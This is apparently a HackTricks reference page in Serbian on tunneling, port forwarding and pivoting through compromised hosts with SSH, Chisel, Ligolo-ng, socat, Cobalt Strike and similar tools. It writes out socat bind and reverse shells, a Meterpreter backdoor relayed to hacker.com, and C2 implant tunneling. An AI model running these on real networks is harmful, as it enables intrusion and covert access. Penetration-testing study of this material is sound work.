# Tuneliranje i prosleđivanje portova

{{#include ../banners/hacktricks-training.md}}

Da biste javno dostupnom releju izložili lokalnu HTTP ili TCP uslugu, pogledajte [izlaganje lokalnih usluga internetu](expose-local-to-the-internet.md). Ovo poglavlje obrađuje prosleđivanje i pivotiranje između hostova.

## Savet za Nmap

> [!WARNING]
> Podrška za proxy u Nmap-u ograničena je na TCP veze i ne utiče na skeniranje pinga, portova ni otkrivanje operativnog sistema. Kada je skener iza SOCKS proxy-ja, **isključite otkrivanje hostova** (`-Pn`) i koristite **TCP connect skeniranje** (`-sT`).<sup>[[5]](#references)</sup>

## **Bash**

**Host -> Jump -> InternalA -> InternalB**

Završna komanda koristi opcije `-u` i `-i` u Evil-WinRM-u za navođenje naloga i WinRM hosta; podrazumevani WinRM port je 5985.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH može da prosleđuje X11 veze, proizvoljne TCP portove i Unix-domain socket-e kroz svoj šifrovani kanal.<sup>[[6]](#references)</sup>

Grafička SSH veza (X)

`-Y` omogućava pouzdano X11 prosleđivanje, a `-C` zahteva kompresiju prosleđenih podataka.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### Remote Port2Port

Otvori novi port na SSH serveru --> Drugi port

Remote (`-R`) forwarding osluškuje na SSH serveru i povezuje se sa lokalnom stranom; eksplicitna bind adresa određuje sa kojih interfejsa može da se pristupi tom listeneru.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Lokalni port --> Kompromitovani host (SSH) --> Third_box:Port

Local (`-L`) prosleđivanje osluškuje na klijentu i povezuje se sa odredištem sa strane SSH servera.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### Port2hostnet (proxychains)

Lokalni port --> kompromitovani host (SSH) --> bilo gde

Dynamic (`-D`) forwarding kreira lokalni SOCKS4/SOCKS5 listener čije se konekcije otvaraju sa udaljene strane.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### Više skokova pomoću ProxyJump

`-J`/`ProxyJump` povezuje se sa ciljem preko jednog ili više jump hostova razdvojenih zarezima. Opcije prosleđivanja i dalje se odnose na konačnu SSH vezu, pa SOCKS listener u nastavku otvara odredišta sa `internal-target`, a ne sa prvog bastiona. Tako se izbegava prijavljivanje na jump host i pokretanje drugog SSH klijenta na njemu.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Opcije specifične za hostove za jump mašine treba smestiti u `~/.ssh/config`; konfiguracija iz komandne linije namenjena odredištu ne primenjuje se automatski na posredne hostove.<sup>[[6]](#references)</sup>

### Reverse Port Forwarding

Ovo je korisno za dobijanje reverse shell-ova sa internih hostova preko DMZ-a do vašeg hosta:

Podešavanje `GatewayPorts` na serveru određuje da li remote forward može da se veže izvan loopback interfejsa; podrazumevana vrednost je `no`.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### VPN-Tunnel

Ovaj primer zasnovan na root nalogu kreira tunel uređaje na oba hosta. Server mora da dozvoli prosleđivanje tun saobraćaja, a izabrani nalog mora da ima pristup tun uređaju; `PermitRootLogin yes` je jedan od načina da se ovde koristi nalog `root`.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Omogućite prosleđivanje na strani servera

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

Postavite novu rutu na strani klijenta

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Bezbednost – Terrapin Attack (CVE-2023-48795)**  
> OpenSSH 9.6 dodao je strict-KEX ekstenziju za zaštitu od Terrapin napada na integritet u ranoj fazi transporta. Ažurirajte obe strane kad god je to moguće, a za starije implementacije pratite smernice proizvođača umesto da pretpostavite da je prosleđeni kanal zaštićen samo na osnovu verzije.<sup>[[8]](#references)</sup>

## SSHUTTLE

Možete **tunelirati** sav **saobraćaj** ka **podmreži** kroz host koristeći **ssh**.\
Na primer, proslediti sav saobraćaj koji ide ka 10.10.10.0/24

`sshuttle` omogućava transparentno proksiranje preko SSH-a i podržava izbor podmreža i prilagođenu SSH komandu, kao što je prikazano ispod.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Povezivanje pomoću privatnog ključa

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

`portfwd` u Metasploit-u podržava lokalno i udaljeno prosleđivanje, dok je njegov SOCKS proxy modul namenjen radu sa rutama sesija ili `autoroute`-om i u ovim primerima podrazumevano osluškuje na portu 1080.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Lokalni port --> Kompromitovani host (aktivna sesija) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Drugi način:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Cobalt Strike-ov Beacon može da prosleđuje SOCKS4a/SOCKS5 veze kroz Beacon; `rportfwd` otvara port na kompromitovanom hostu, dok `rportfwd_local` uspostavlja vezu sa odredištem sa Cobalt Strike klijenta.<sup>[[13]](#references)[[14]](#references)</sup>

### SOCKS proxy

Otvorite port na Team Server-u na interfejsima preko kojih saobraćaj treba da se rutira kroz Beacon.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> U ovom slučaju, **port se otvara na Beacon hostu**, a ne na Team Serveru, i saobraćaj se šalje na Team Server, a zatim odatle na navedeni host:port.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Упутство за reverse-forwarding наводи следеће понашање:<sup>[[14]](#references)</sup>

- Beacon-ов reverse port forward је осмишљен да **тунелује саобраћај до Team Server-а, а не да га прослеђује између појединачних машина**.
- Саобраћај се **тунелује унутар Beacon-овог C2 саобраћаја**, укључујући P2P везе.
- Високи портови обично избегавају ограничења привилегованих портова, али и даље важе смернице циљног оперативног система и постојећи слушаоци.

### rPort2Port local

> [!WARNING]
> У овом случају, **порт се отвара на Beacon хосту**, а не на Team Server-у, а **саобраћај се шаље Cobalt Strike клијенту** (не Team Server-у), па се одатле прослеђује до наведеног хоста:порта.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## Yggdrasil userspace overlay sa yggstack

[Yggstack](https://github.com/yggdrasil-network/yggstack) se povezuje na Yggdrasil-ovu šifrovanu IPv6 mesh mrežu bez TUN interfejsa ili administratorskih privilegija. Omogućava lokalni SOCKS5 listener za veze ka overlay mreži i TCP prosleđivanje u oba smera.<sup>[[64]](#references)</sup> Pivot mora da može da dosegne konfigurisani peer, a krajnja tačka operatera takođe mora da se poveže na mesh mrežu da bi dosegla svoju overlay adresu.<sup>[[65]](#references)</sup>

Generišite konfiguraciju i dodajte URI dostupnog peer-a u odeljak `Peers`, a zatim izaberite SOCKS listener ili režim izlaganja udaljenog porta.<sup>[[64]](#references)[[65]](#references)</sup> Potonji izlaže servis vezan za `127.0.0.1:8080` na portu `18080` Yggdrasil adrese tog čvora, a ne na običnom Internetu. Na javnoj mesh mreži, drugi overlay čvorovi mogu da dođu do izloženog servisa, pa peer veza nije granica kontrole pristupa.<sup>[[64]](#references)[[66]](#references)</sup> Naredne komande predstavljaju alternativna pokretanja istog čvora.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Go agent može da ugradi userspace stack umesto da pokreće zaseban `yggstack` proces. ESET je dokumentovao implementaciju koja je pri svakom pokretanju generisala novi Ed25519 identitet, menjajući njegovu overlay IPv6 adresu, i postavljala prazne `NodeInfo` i `NodeInfoPrivacy` vrednosti kako bi ograničila otkrivanje metapodataka o čvoru. Komunicirala je sa HTTPS endpointom unutar mreže i mogla je da izloži lokalni TCP listener preko svoje overlay adrese.<sup>[[64]](#references)[[67]](#references)</sup>

Overlay može da sakrije krajnje odredište iz uobičajenog prikaza izlaznog saobraćaja, ali ne i peer veze ili izvornu IP adresu vidljivu direktnim peerovima. Yggdrasil ne pruža anonimnost.<sup>[[66]](#references)[[67]](#references)</sup> Pogledajte [privatnost mreže i anonimna povezanost](../privacy/network-privacy-and-anonymous-connectivity.md) za razliku između šifrovanog transporta i anonimnosti.

## Tailcat: TCP prosleđivanje u userspace-u bez naloga

Tailcat koristi Tailscale-ov WireGuard/NAT-traversal/DERP data plane bez Tailscale control plane-a. Nisu mu potrebni ni Tailscale nalog ni administratorske privilegije, a ne instalira host rute niti menja DNS. Za razliku od [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) ili [BOFScale tailnet-a](#bofscale---cdn-fronted-in-process-tailnet), koji radi unutar procesa, server deli *tailcat adresu* van kanala. Klijent koristi tu adresu da pristupi portu koji pruža udaljeni čvor.<sup>[[62]](#references)</sup>

Za TCP servis koji već sluša na portu `4444` udaljenog čvora, pokrenite `serve` na tom čvoru i prosledite ispisanu adresu komandi `forward` na klijentu. Druga komanda podrazumevano vezuje `127.0.0.1:18080`, tako da lokalni proces koji podržava samo uobičajene TCP sokete može da se poveže na taj loopback port, dok Tailcat prenosi njegov saobraćaj do udaljenog porta `4444`.<sup>[[62]](#references)</sup> Brojevi portova nisu specifični za Tailcat.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Adresa sadrži javni ključ servera za WireGuard i, podrazumevano u trenutnim izdanjima, pre-shared key. Tretirajte je kao akreditive: server bez ograničenja prihvata peer koji zna adresu. Privremena adresa prestaje da radi kada se server ugasi. Sačuvani ključ `default` omogućava da običan `serve` ponovo koristi stabilnu adresu pri narednim pokretanjima, zato proverite poruku pri pokretanju i ograničite klijente pomoću `serve --allow` ako adresa može biti izložena.<sup>[[62]](#references)</sup>

Veze mogu koristiti direktnu UDP putanju ili DERP relay. Time se izbegava potreba za namenskim C2 domenom, ali mrežna aktivnost ne nestaje.<sup>[[62]](#references)[[63]](#references)</sup>

## BOFScale - tailnet unutar procesa, ispred CDN-a

[BOFScale](https://github.com/NetSPI/BOFscale) pokreće izmenjeni Tailscale overlay unutar Windows C2 implanta, bez instaliranja TUN drajvera ili servisa. Sastoji se od tri komponente: asinhronog CGo `c-shared` `tailscaled` BOF-PE, malog C++ BOF-PE koji komunicira sa lokalnim API-jem i asinhronog `socksportfwd` TCP-to-SOCKS5 mosta.<sup>[[53]](#references)[[54]](#references)</sup>

### TS2021 i DERP kompatibilni sa CDN-om

Tailscale obično koristi vlasničke HTTP nadogradnje za kontrolni kanal TS2021 zasnovan na Noise-u i DERP relay. BOFScale zadržava te tokove bajtova, ali ih prenosi kroz RFC 6455 WebSockets koristeći `Sec-WebSocket-Protocol: ts2021` ili `derp`, tako da Headscale/DERP origin pod kontrolom operatora može da bude iza CDN-a koji prihvata samo standardne WebSocket nadogradnje. Izmenjeni klijent ponavlja pokušaj TS2021 preko WebSockets-a nakon HTTP `500`, ponavlja DERP nakon HTTP `426` i podešava DERP WebSocket dialer da poštuje konfiguraciju host proxy-ja; BOF postavlja `TS_DEBUG_DERP_WS_CLIENT=1` da bi preskočio prvi pokušaj, za koji se zna da ne uspeva.<sup>[[53]](#references)[[54]](#references)</sup>

CDN i origin proxy moraju da očuvaju WebSocket nadogradnje za `/ts2021` i `/derp`, prosleđuju `/key` kao običan HTTP i isključe interna read/write vremenska ograničenja jer relay sesije mogu ostati otvorene neograničeno. Isporučena Headscale konfiguracija omogućava `verify_clients`, objavljuje samo ugrađenu DERP mapu operatora i ostavlja `derp.urls` praznim da bi sprečila prelazak na relay-e kojima upravlja Tailscale.<sup>[[53]](#references)[[54]](#references)</sup>

### Demon unutar procesa i kontrola preko imenovane cevi

Ako nije drugačije podešeno, ulazna tačka BOF-a pokreće `tailscaled` sa opcijama `-tun=userspace-networking`, `-state mem:` i `-no-logs-no-support`, a zatim kreira cev sa UUID nazivom. Preusmerava Go stdout/stderr kroz OS cev do Beacon output API-ja, pa kompletan demon i Go runtime ostaju u memoriji, ali se stanje i logovi ne upisuju u Tailscale direktorijum.<sup>[[53]](#references)[[54]](#references)</sup>

Laki klijent rekonstruiše Tailscale-ov HTTP/1.0 lokalni API preko te cevi. Otvara cev sa `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` zato što demonov `safesocket` sloj vrši impersonaciju klijenta cevi, šalje `Tailscale-Cap: 125` i mapira lokalni API na operacije `up`, `down`, `status`, oglašavanje ruta i gašenje.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Nemojte da uklanjate ručno mapiran Go BOF-PE nakon što zatražite gašenje demona: runtime i gorutine garbage collectora mogu nastaviti da izvršavaju kod iz memorije koju loader odmapira. Pokrenite `tailscaled` u privremenom procesu i prekinite taj proces radi konačnog čišćenja.<sup>[[54]](#references)</sup>

### Prosleđivanje saobraćaja koji potiče sa hosta kroz userspace SOCKS5

Dolazne tailnet veze i oglašene subnet rute rade unutar userspace mrežnog steka, ali uobičajeni procesi na kompromitovanom hostu nemaju OS rutu u overlay. Zato `socksportfwd` osluškuje na TCP portu dostupnom žrtvi, uspostavlja SOCKS5 `NO AUTH` vezu sa daemon-ovim listener-om `0.0.0.0:1080`, šalje `CONNECT` za odredište na tailnet-u i asinhrono prosleđuje saobraćaj u oba smera. Kada je cilj MagicDNS naziv, koristi `ATYP_DOMAIN`, pa `tailscaled` razrešava naziv bez izlaganja Windows resolver-u.<sup>[[53]](#references)[[54]](#references)</sup>

U nastavku je prikazan minimalni tok rada operatora; i operatorski čvor i implant moraju da koriste izmenjene binarne fajlove jer stock Tailscale ne može da radi kroz ovaj CDN dizajn.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Lokalno prosleđivanje može da razdvoji prividni listener za autentifikaciju od relay alata: naterajte mašinu da se autentifikuje na vezani port kompromitovanog hosta, prosledite saobraćaj kroz tailnet do `ntlmrelayx`, a zatim ga relay-ujte dalje do AD CS, LDAP-a, HTTP-a, SMB-a ili drugog kompatibilnog odredišta. Pogledajte [WebDAV NTLM coercion](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) i [ESC8 relay to AD CS](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) za faze specifične za ranjivost; BOFScale služi samo za prenos.<sup>[[54]](#references)</sup>

### Detekcija

Tražite kombinaciju indikatora, a ne samo jedan slab indikator: Go runtime u procesu koji obično nije zasnovan na Gou, UUID cev sa permisivnim SDDL-om `D:(A;;GA;;;WD)`, neočekivani SOCKS listener na `0.0.0.0:1080` i dugotrajne TLS WebSocket veze ka CDN adresama. Ako se TLS inspekcija vrši, označite `Sec-WebSocket-Protocol: derp` ili `ts2021` kada proces koji ih poseduje nije ovlašćena `tailscaled` usluga. Pravila `bofscale.yar` u repozitorijumu obezbeđuju memorijske potpise za sve tri BOF-PE komponente.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Projekat nudi krajnje tačke web tunela kao što su `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` i `tunnel.php`; otpremite jednu podržanu krajnju tačku pre pokretanja lokalnog proxy-ja.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Možete ga preuzeti sa stranice izdanja na adresi [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel prenosi TCP/UDP saobraćaj preko HTTP-a koristeći vezu zaštićenu SSH-om; koristite kompatibilne verzije klijenta i servera i proverite sintaksu komandi za izabrano izdanje.<sup>[[16]](#references)</sup>

### socks

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### Prosleđivanje portova

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel) prenosi statička ili dinamička prosleđivanja preko WebSocket-a, HTTP/2 ili WebTransport-a (HTTP/3 preko QUIC-a). Aktuelne verzije podržavaju TCP, UDP, Unix sockets, stdio, SOCKS5, HTTP proxying i Linux listeners za transparent proxy u forward i reverse režimima.<sup>[[52]](#references)</sup>

### Reverse SOCKS5 pivot

Pokrenite server na napadačevoj mašini i podesite pivot da se poveže ka spolja pomoću `-R`. U ovom smeru SOCKS5 listener se kreira na **serveru**, dok tražene konekcije potiču iz mreže **client/pivot** uređaja.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Obrnuto statičko prosleđivanje koristi isti smer. Na primer, sledeće izlaže `10.10.10.20:445`, kojem se može pristupiti preko pivota, na loopback portu napadača `8445`:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### Detalji izlaznog saobraćaja i transporta

- Dodajte `-p http://user:pass@proxy:8080` klijentu da biste prošli kroz eksplicitni HTTP proxy. Koristite `socks5h://127.0.0.1:1080` u klijentima kao što je `curl` (ili omogućite proxied DNS u aplikaciji) da bi se interna imena razrešavala izvan tunela, umesto da procure do lokalnog resolvera.<sup>[[52]](#references)</sup>
- `wss://` bira WebSocket zaštićen TLS-om. Klijent sa `https://` bira HTTP/2, ali baferovanje ili konverzija u HTTP/1 koju obavljaju reverse proxyji/CDN-ovi često prekidaju dvosmerni tok; prilikom testiranja ovog režima, izložite wstunnel server direktno.<sup>[[52]](#references)</sup>
- `wts://` bira WebTransport preko QUIC-a. Pokrenite server sa `--enable-webtransport` (ili URL-om za slušanje `wts://`) i dozvolite UDP na portu za slušanje. Ovaj režim ne može da prođe kroz konvencionalni HTTP `CONNECT` proxy zato što taj proxy prenosi TCP.<sup>[[52]](#references)</sup>

> [!WARNING]
> Uzvodni projekat upozorava da ugrađeni self-signed sertifikat ne treba smatrati zaštitom privatnosti. Prednost dajte važećem prilagođenom sertifikatu uz `--tls-verify-certificate` (ili mTLS), držite proxy listenere na loopback interfejsu osim ako je udaljeni pristup nameran i tunelirajte već bezbedne protokole kada je poverljivost važna.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ng vodič za brzi početak opisuje TUN interfejs na proxyju, proveru otiska sertifikata agenta i podešavanje ruta za tuneliranu mrežu.<sup>[[17]](#references)</sup>

### Tunneling

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### Povezivanje agenta i osluškivanje

Ligolo-ng može da doda listenere na agentu koji prosleđuju saobraćaj na adresu na strani proxy-ja, a njegov rezervisani opseg `240.0.0.0/4` može da se rutira kako bi se pristupilo servisima lokalnim za agenta.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### Lokalni portovi Access Agenta

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot pokreće obrnuti tunel sa žrtvinog sistema i izlaže SOCKS4 proxy na loopback adresi napadača; njegov README takođe dokumentuje kredencijale za NTLM proxy i opcije za hash.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

Pivot kroz **NTLM proxy**

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

Socat povezuje tipove adresa kao što su `TCP-LISTEN`, `EXEC`, `SOCKS4A`, `OPENSSL` i `PROXY`; primeri u nastavku kombinuju te dokumentovane krajnje tačke.<sup>[[21]](#references)</sup>

### Bind shell

```bash
victim> socat TCP-LISTEN:1337,reuseaddr,fork EXEC:bash,pty,stderr,setsid,sigint,sane
attacker> socat FILE:`tty`,raw,echo=0 TCP4:<victim_ip>:1337
```

### Reverse shell

```bash
attacker> socat TCP-LISTEN:1337,reuseaddr FILE:`tty`,raw,echo=0
victim> socat TCP4:<attackers_ip>:1337 EXEC:bash,pty,stderr,setsid,sigint,sane
```

### Port2Port

```bash
socat TCP4-LISTEN:<lport>,fork TCP4:<redirect_ip>:<rport> &
```

### Port2Port kroz socks

```bash
socat TCP4-LISTEN:1234,fork SOCKS4A:127.0.0.1:google.com:80,socksport=5678
```

### Meterpreter preko SSL Socat

```bash
#Create meterpreter backdoor to port 3333 and start msfconsole listener in that port
attacker> socat OPENSSL-LISTEN:443,cert=server.pem,cafile=client.crt,reuseaddr,fork,verify=1 TCP:127.0.0.1:3333
```

```bash
victim> socat.exe TCP-LISTEN:2222 OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|TCP:hacker.com:443,connect-timeout=5
#Execute the meterpreter
```

Možete proći kroz **proxy bez autentifikacije** koristeći socat-ov dokumentovani tip adrese `PROXY`, tako što ćete izvršiti ovu liniju umesto prethodne u konzoli žrtve.<sup>[[21]](#references)</sup>

```bash
OPENSSL,verify=1,cert=client.pem,cafile=server.crt,connect-timeout=5|PROXY:hacker.com:443,connect-timeout=5|TCP:proxy.lan:8080,connect-timeout=5
```

[https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/](https://funoverip.net/2011/01/reverse-ssl-backdoor-with-socat-and-metasploit/)

### SSL Socat tunel

**/bin/sh konzola**

Napravite sertifikate na obe strane: klijentskoj i serverskoj.

```bash
# Execute these commands on both sides
FILENAME=socatssl
openssl genrsa -out $FILENAME.key 1024
openssl req -new -key $FILENAME.key -x509 -days 3653 -out $FILENAME.crt
cat $FILENAME.key $FILENAME.crt >$FILENAME.pem
chmod 600 $FILENAME.key $FILENAME.pem
```

```bash
attacker-listener> socat OPENSSL-LISTEN:433,reuseaddr,cert=server.pem,cafile=client.crt EXEC:/bin/sh
victim> socat STDIO OPENSSL-CONNECT:localhost:433,cert=client.pem,cafile=server.crt
```

### Remote Port2Port

Povežite lokalni SSH port (22) sa portom 443 na hostu napadača.

```bash
attacker> sudo socat TCP4-LISTEN:443,reuseaddr,fork TCP4-LISTEN:2222,reuseaddr #Redirect port 2222 to port 443 in localhost
victim> while true; do socat TCP4:<attacker>:443 TCP4:127.0.0.1:22 ; done # Establish connection with the port 443 of the attacker and everything that comes from here is redirected to port 22
attacker> ssh localhost -p 2222 -l www-data -i vulnerable #Connects to the ssh of the victim
```

## Plink.exe

Plink je PuTTY-jev alat za povezivanje iz komandne linije, sa SSH opcijama za prosleđivanje sličnim onima u `ssh`-u.<sup>[[22]](#references)</sup>

Za SSH port koristite veliko slovo `-P`. Opcija `-pw` je zadržana radi kompatibilnosti, ali otkriva lozinku na listi procesa; kad god je moguće, prednost dajte autentifikaciji ključem ili opciji `-pwfile`.<sup>[[22]](#references)[[23]](#references)</sup>

Pošto će se ovaj binarni fajl izvršavati na žrtvinoj mašini, a u pitanju je SSH klijent, otvorite SSH servis i port za povratnu vezu; u sledećem primeru, opcija `-R` prosleđuje lokalno dostupan port na mašinu napadača.<sup>[[22]](#references)</sup>

```bash
echo y | plink.exe -l <Our_valid_username> -pw <valid_password> [-P <port>] -R <port_ in_our_host>:<next_ip>:<final_port> <your_ip>
echo y | plink.exe -l root -pw password [-P 2222] -R 9090:127.0.0.1:9090 10.11.0.41 #Local port 9090 to out port 9090
```

## Windows netsh

### Port2Port

Koristite kontekst sa dozvolama koje host zahteva prilikom kreiranja ili menjanja trajnih pravila `portproxy`. Microsoft dokumentuje forme `v4tov4` za dodavanje, prikaz i brisanje koje se koriste ispod.<sup>[[24]](#references)</sup>

```bash
netsh interface portproxy add v4tov4 listenaddress= listenport= connectaddress= connectport= protocol=tcp
# Example:
netsh interface portproxy add v4tov4 listenaddress=0.0.0.0 listenport=4444 connectaddress=10.10.10.10 connectport=4444
# Check the port forward was created:
netsh interface portproxy show v4tov4
# Delete port forward
netsh interface portproxy delete v4tov4 listenaddress=0.0.0.0 listenport=4444
```

### Implementacija `portproxy` pomoću zakazanog zadatka

